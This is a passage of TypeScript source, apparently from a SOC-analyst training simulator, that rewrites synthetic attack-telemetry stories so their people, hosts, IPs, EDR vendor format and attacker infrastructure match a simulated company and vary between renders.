  const subStr = (str: string) => { let o = str; for (const [f, t] of clean) if (o.includes(f)) o = o.split(f).join(t); return o; };
  // Nothing to change AND no EDR schema to normalise → return the story untouched.
  if (clean.length === 0 && !targetNs && !assets) return s;

  // Every structured sub-object is rewritten, not just process/network/raw: the victim
  // swap used to miss `file` (playtest 2026-09-27: file.path C:\Users\d.rosen\… beside a
  // raw C:\Users\d.morgan\… in the SAME log), and registry/dns/cloud/user carry names too.
  const rep = <T,>(v: T): T => (v ? (deepReplace(v, clean) as T) : v);
  const adaptedEvents = s.events.map(e => {
    const adapted = {
      ...e,
      // Other story identities keep their name but take the company's domain.
      user_email: victim && e.user_email === victim && replacement ? replacement : (e.user_email ? subStr(e.user_email) : e.user_email),
      // A machine maps onto a company host; a service FQDN (aad.nexacorp.com) takes the
      // company's identity like every other string.
      hostname:   e.hostname && hostMap.has(e.hostname) ? hostMap.get(e.hostname)! : e.hostname?.includes(".") ? subStr(e.hostname) : e.hostname,
      src_ip:     e.src_ip && ipMap.has(e.src_ip) ? ipMap.get(e.src_ip)! : e.src_ip,
      dst_ip:     e.dst_ip && ipMap.has(e.dst_ip) ? ipMap.get(e.dst_ip)! : e.dst_ip,
      description: e.description ? fixRoleWords(subStr(e.description)) : e.description,
      // The decoy's explanation and IT's answer name the same people and tenant (the report
      // shows them; an approved-ticket record in the feed quotes the explanation).
      fp_explanation: e.fp_explanation ? subStr(e.fp_explanation) : e.fp_explanation,
      blend_note: e.blend_note ? subStr(e.blend_note) : e.blend_note,
      it_verify_message: e.it_verify_message ? subStr(e.it_verify_message) : e.it_verify_message,
      it_context: e.it_context ? { ...e.it_context, message: subStr(e.it_context.message) } : e.it_context,
      process: rep(e.process),
      network: rep(e.network),
      file: rep(e.file),
      registry: rep(e.registry),
      dns: rep(e.dns),
      cloud: rep(e.cloud),
      user: rep(e.user),
      raw: rep(e.raw),
      // The domain controller's side of a spray (windows_security companions) names the same people as the feed rows.
      ...((e as { _burst?: unknown })._burst ? { _burst: rep((e as { _burst?: unknown })._burst) } : {}),
      ...(office && e.geo ? { geo: rep(e.geo) } : {}),
    };
    // A row from NexaCorp's office now comes from this company's office: its place goes with the address.
    if (nxSwap && e.src_ip === nxEgress) {
      const place: [string, string][] = [["United Kingdom", nxSwap.country], ["London", nxSwap.city]];
      // ...and so does its network: the authored carrier (NexaCorp's BT line) is not this office's.
      const carrier = /(^|\.)(asNumber|asOrg|isp|autonomousSystemNumber)$|securityContext\.domain$/;
      adapted.raw = adapted.raw ? Object.fromEntries(Object.entries(deepReplace(adapted.raw, place) as Record<string, unknown>).filter(([k]) => !carrier.test(k))) as typeof adapted.raw : adapted.raw;
      if (adapted.geo) { const { asn: _a, as_org: _o, isp: _i, ...g } = deepReplace(adapted.geo, place) as NonNullable<typeof adapted.geo> & { asn?: unknown; as_org?: unknown; isp?: unknown }; void _a; void _o; void _i; adapted.geo = g as typeof adapted.geo; }
      if (adapted.description) adapted.description = deepReplace(adapted.description, place) as string;
    }
    // Reshape a foreign-EDR raw block into the company's own vendor convention.
    if (adapted.source === "edr" && targetNs && edrNsOfKeys(adapted.raw) && edrNsOfKeys(adapted.raw) !== targetNs) {
      // The authored vendor's keys go - keep what they said about the file and the process
      // in the structured fields first, or the target EDR renders "a threat on an unknown file".
      const f = edrFacts(adapted);
      if (!adapted.file && f.file.path) adapted.file = { path: f.file.path, name: f.file.name, sha256: f.file.sha256, md5: f.file.md5 };
      const pname = f.proc.name ?? f.proc.path?.split(/[\\/]/).pop();
      if (!adapted.process && pname) {
        // The account and hash too - a reshape that dropped crowdstrike.UserName rendered an lsass access with no user.
        const user = f.user ? (f.userDomain ? `${f.userDomain}\\${f.user}` : f.user) : undefined;
        adapted.process = { name: pname, pid: f.proc.pid ?? 0, path: f.proc.path, cmdline: f.proc.cmdline, parent_name: f.parent.name,
          ...(user ? { user } : {}), ...(f.proc.sha256 ? { hash: { sha256: f.proc.sha256, md5: f.proc.md5 } } : {}) };
      }
      // A cross-process access (lsass target, granted rights) has no structured field: it rides on the event's endpoint facts.
      if (f.access) stashThread(adapted, { access: f.access });
      adapted.raw = reshapeEdrRaw(adapted, targetNs) as typeof adapted.raw;
    }
    // An endpoint row that says nothing about its OS runs on what the company's host runs (withHostOs).
    return withHostOs(adapted, companyId);
  });

  // One story → one set of endpoint identities (image path / hash per host, parent facts, writers, SIDs, logon ids).
  const threaded = threadEndpointStory(threadHostIps(normalizeLogonIds(assets ? pinDomainEventsToDc(adaptedEvents, assets.dc, assets.domain) : adaptedEvents)));
  // One person, one job (QA 2026-11-12): a story's title chip for a company person is the title that person
  // has everywhere else in the company's feed, never the job the story was authored with.
  const titles = canonicalTitles(companyPool, assets);
  // Every endpoint row the company sees speaks its own product: a Defender-format name on a Falcon row outs the story.
  const spoken = threaded.map(e => withVendorThreatName(e));
  const placed = { ...s, events: titles.size ? spoken.map(e => {
    const t = e.user_email ? titles.get(e.user_email.toLowerCase()) : undefined;
    return t && e.user_title && e.user_title !== t ? { ...e, user_title: t } : e;
  }) : spoken };
  // Last: this render's attacker infrastructure (variation.ts), so the same storyline never shows the same addresses twice.
  // Its own stream: the swap never shifts the draws a Team session makes after this story.
  const vrnd = vary.seed !== undefined ? streamOf(`${vary.seed}:${companyId ?? ""}`, `vary:${s.id}`)
    : rnd === Math.random ? Math.random : streamOf(`fixed:${companyId ?? ""}`, `vary:${s.id}`);
  // A live single-player draw (no seed, Math.random) passes no session set: the addresses and domains already
  // drawn in this browser keep two storylines of one shift from sharing an attacker (QA 2026-11-12: one IP
  // was both a ClickFix C2 and a phishing sender). Seeded and fixed draws stay replayable.
  const live = vary.seed === undefined && rnd === Math.random;
  // Tal 2026-12-06: the remote-access tool a story uses is drawn too (AnyDesk, TeamViewer, ScreenConnect).
  const recast = varyRemoteTool(placed, vary.seed !== undefined ? streamOf(`${vary.seed}:${companyId ?? ""}`, `rmm:${s.id}`)
    : rnd === Math.random ? Math.random : streamOf(`fixed:${companyId ?? ""}`, `rmm:${s.id}`)).story;
  // VAR-004: the attacker's own artifacts too (hashes, lure and payload names, user agent, generated domains), and
  // every encoded command re-encoded with this render's values. Team Training opts out (artifacts: false).
  const artifacts = vary.artifacts !== false;
  const infra = varyAttackerInfra(recast, companyPool, companyId, vrnd, { reserved: catalogIps(), used: vary.usedIps ?? (live ? liveDrawn(LIVE_IPS) : undefined) });
  const doms = varyAttackerDomains(infra.story, companyPool, vrnd, { used: vary.usedDomains ?? (live ? liveDrawn(LIVE_DOMAINS) : undefined), reencode: artifacts });
  let withDomains = doms.story;
  if (artifacts) {
    const artKey = vary.seed !== undefined ? `${vary.seed}:${companyId ?? ""}:${s.id}` : live ? `live:${Math.random()}:${s.id}` : `fixed:${companyId ?? ""}:${s.id}`;
    // The attacker's hosts of this render (drawn domains and addresses, and attacker-style domains kept as authored):
    // a file served from one of them is the attacker's file.
    const attackerHosts = [...Object.values(doms.domains), ...Object.values(infra.variation.ips), ...attackerDomainsOf(withDomains.events)];
    const art = varyAttackerArtifacts(withDomains, companyPool, artKey, { used: vary.usedNames, attackerHosts });
    // The decoded command gets every rewrite its plain-text neighbours got: the re-homing (people, hosts, domain:
    // a command authored for n.katz now names this render's victim) and this render's attacker values.
    const swaps = composeSwaps(infra.variation.ips, doms.domains, art.variation);
    const re = reencodeCommands(art.story, t => swaps(subStr(t)));
    withDomains = re.story;
    vary.onVariation?.({ ips: infra.variation.ips, domains: doms.domains, ...art.variation, blobs: re.blobs });
  } else vary.onVariation?.({ ips: infra.variation.ips, domains: doms.domains, hashes: {}, names: {}, uas: {}, dga: {}, blobs: {} });
  // Every address in its one place and network (addressPlaces.ts): each record and the intel lookup agree.
  return { ...withDomains, events: placeRows(withDomains.events, companyId) };
}

/**
 * Each company person's job title as the company's own feed shows it (the title most of their rows carry),
 * else the roster's. Keys are lower-case addresses.
 */
export function canonicalTitles(companyPool: TelemetryEvent[], assets?: { domain: string; roster: { name: string; title: string }[] }): Map<string, string> {
  const counts = new Map<string, Map<string, number>>();
  for (const e of companyPool) {
    const t = e.user_title ?? (e.user as { title?: string } | undefined)?.title;
    if (!e.user_email || !t) continue;
    const k = e.user_email.toLowerCase();
    const m = counts.get(k) ?? new Map<string, number>();
    m.set(t, (m.get(t) ?? 0) + 1); counts.set(k, m);
  }
  const out = new Map<string, string>();
  for (const [k, m] of counts) out.set(k, [...m.entries()].sort((a, b) => b[1] - a[1])[0][0]);
  if (assets) for (const r of assets.roster) { const k = `${r.name}@${assets.domain}`.toLowerCase(); if (!out.has(k)) out.set(k, r.title); }
  return out;
}

/**
 * One address per host across a story: the EDR's local IP and the firewall's source IP of
 * the same workstation must agree, or the analyst's first pivot (EDR ↔ firewall by IP)
 * fails. The address the story's own outbound network rows show wins; host telemetry
 * without one - or with a conflicting private one - takes it.
 */
const PRIVATE_V4 = /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/;
const HOST_SOURCES = new Set(["edr", "sysmon", "av", "windows_security"]);
function threadHostIps(events: TelemetryEvent[]): TelemetryEvent[] {
  const ipOf = new Map<string, string>();
  const note = (host: string | undefined, ip: string | undefined) => {
    if (host && ip && PRIVATE_V4.test(ip) && !ipOf.has(host)) ipOf.set(host, ip);
  };
  // Outbound network rows first (their src is unambiguously the host), then host telemetry.
  for (const e of events) if (["firewall", "proxy", "dns"].includes(e.source)) note(e.hostname, e.src_ip);
  for (const e of events) if (HOST_SOURCES.has(e.source) && e.event_type !== "net_connection" && !isPeerAddressedRecord(e)) note(e.hostname, e.src_ip);
  if (!ipOf.size) return events;
  return events.map(e => {
    const ip = e.hostname ? ipOf.get(e.hostname) : undefined;
    if (!ip || !HOST_SOURCES.has(e.source) || e.src_ip === ip) return e;
    // A host's network event keeps an authored source (inbound: that is the remote peer).
    if (e.event_type === "net_connection" && e.src_ip) return e;
    // So does a remote logon / share access / NTLM validation: its IpAddress is the peer.
    if (isPeerAddressedRecord(e)) return e;
    if (e.src_ip && !PRIVATE_V4.test(e.src_ip)) return e;
    return { ...e, src_ip: ip };
  });
}

/**
 * An EDR alert authored with only a hash (an MDE alert's SHA256) names the file the rest
 * of the story already showed with that hash - every EDR records the file a threat is
 * about, so a SentinelOne / CrowdStrike rendering must not come out as "unknown".
 */
function threadFilesByHash(events: TelemetryEvent[]): TelemetryEvent[] {
  const HASH_KEYS = ["mde.SHA256", "SHA256", "file.hash.sha256", "crowdstrike.SHA256HashData", "s1.threat.sha256", "sophos.sha256"];
  const byHash = new Map<string, NonNullable<TelemetryEvent["file"]>>();
  for (const e of events) {
    if (e.file?.sha256 && e.file.path) byHash.set(e.file.sha256.toLowerCase(), e.file);
    const pp = e.process?.path;
    const ph = (e.raw?.["process.hash.sha256"] ?? e.raw?.["SHA256"]) as string | undefined;
    if (pp && ph && !byHash.has(ph.toLowerCase())) byHash.set(ph.toLowerCase(), { path: pp, name: pp.split(/[\\/]/).pop(), sha256: ph });
  }
  if (!byHash.size) return events;
  return events.map(e => {
    if (e.source !== "edr" || e.file?.path || e.process?.name) return e;
    const h = HASH_KEYS.map(k => e.raw?.[k]).find((v): v is string => typeof v === "string" && /^[a-f0-9]{64}$/i.test(v));
    const known = h ? byHash.get(h.toLowerCase()) : undefined;
    return known ? { ...e, file: { ...known } } : e;
  });
}

// ── Entity-model guards (P0-4, 2026-09-27 live playtest) ─────────────────────
// Domain-scope Windows events are written by the domain controller that processed
// the change - never by a workstation. Global/universal group changes and Kerberos
// ticket events are DC-only by definition; account-lifecycle events are DC-side when
// the target account lives in the domain (TargetDomainName ≠ the host itself).
const DC_ONLY_EVENT_IDS = new Set(["4728", "4729", "4756", "4757", "4768", "4769", "4771"]);
const DOMAIN_ACCOUNT_EVENT_IDS = new Set(["4720", "4722", "4725", "4726", "4738", "4740", "4767"]);
const HOST_KEY = /(^|\.)(computer_name|Computer|ComputerName|DeviceName)$|^host\.(name|hostname)$/;

function winEventId(raw: Record<string, unknown> | undefined): string {
  if (!raw) return "";
  return String(raw["winlog.event_id"] ?? raw["event.code"] ?? raw["EventID"] ?? raw["event_id"] ?? "");
}

function pinDomainEventsToDc(events: TelemetryEvent[], dc: string, domain: string): TelemetryEvent[] {
  return events.map(e => {
    if (e.source !== "windows_security" && e.source !== "ad") return e;
    const id = winEventId(e.raw);
    if (!id || !e.hostname || e.hostname === dc) return e;
    let domainScope = DC_ONLY_EVENT_IDS.has(id);
    if (!domainScope && DOMAIN_ACCOUNT_EVENT_IDS.has(id)) {
      const tdn = Object.entries(e.raw ?? {}).find(([k]) => /TargetDomainName$/.test(k))?.[1];
      const short = e.hostname.split(".")[0].toUpperCase();
      domainScope = typeof tdn === "string" && tdn.trim() !== "" && tdn.toUpperCase() !== short && tdn.toUpperCase() !== "BUILTIN";
    }
    if (!domainScope) return e;
    const old = e.hostname;
    const raw: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(e.raw ?? {})) {
      raw[k] = HOST_KEY.test(k) && typeof v === "string"
        ? (v.includes(".") ? `${dc}.${domain}` : dc)
        : v;
    }
    return { ...e, hostname: dc, raw, description: e.description ? e.description.split(old).join(dc) : e.description };
  });
}

// A Windows LogonId is a per-machine session handle: the same value on two hosts is
// two unrelated sessions, and teaching "same LogonId ⇒ same session" across machines
// is a wrong pivot. When a story reuses one LogonId on several hosts, the first host
// keeps it and every other host gets its own stable value.
const WELL_KNOWN_LOGON_IDS = new Set(["0x3e7", "0x3e4", "0x3e5", "0x0", "0x3e3", "-", ""]);
function normalizeLogonIds(events: TelemetryEvent[]): TelemetryEvent[] {
  const firstHost = new Map<string, string>();
  const isLogonKey = (k: string) => /LogonId$/i.test(k);
  for (const e of events) {
    if (!e.hostname) continue;
    for (const [k, v] of Object.entries(e.raw ?? {})) {
      if (!isLogonKey(k) || typeof v !== "string" || WELL_KNOWN_LOGON_IDS.has(v.toLowerCase())) continue;
      if (!firstHost.has(v)) firstHost.set(v, e.hostname);
    }
  }
  const derive = (v: string, host: string) => {
    let x = 2166136261; const s = `${v}@${host}`;
    for (let i = 0; i < s.length; i++) { x ^= s.charCodeAt(i); x = Math.imul(x, 16777619); }
    return "0x" + ((x >>> 0) % 0xfffffff + 0x1000000).toString(16).toUpperCase();
  };
  return events.map(e => {
    if (!e.hostname || !e.raw) return e;
    let changed = false;
    const raw: Record<string, unknown> = {};
    for (const [k, v] of Object.entries(e.raw)) {
      if (isLogonKey(k) && typeof v === "string" && firstHost.has(v) && firstHost.get(v) !== e.hostname) {
        raw[k] = derive(v, e.hostname); changed = true;
      } else raw[k] = v;
    }
    return changed ? { ...e, raw } : e;
  });
}
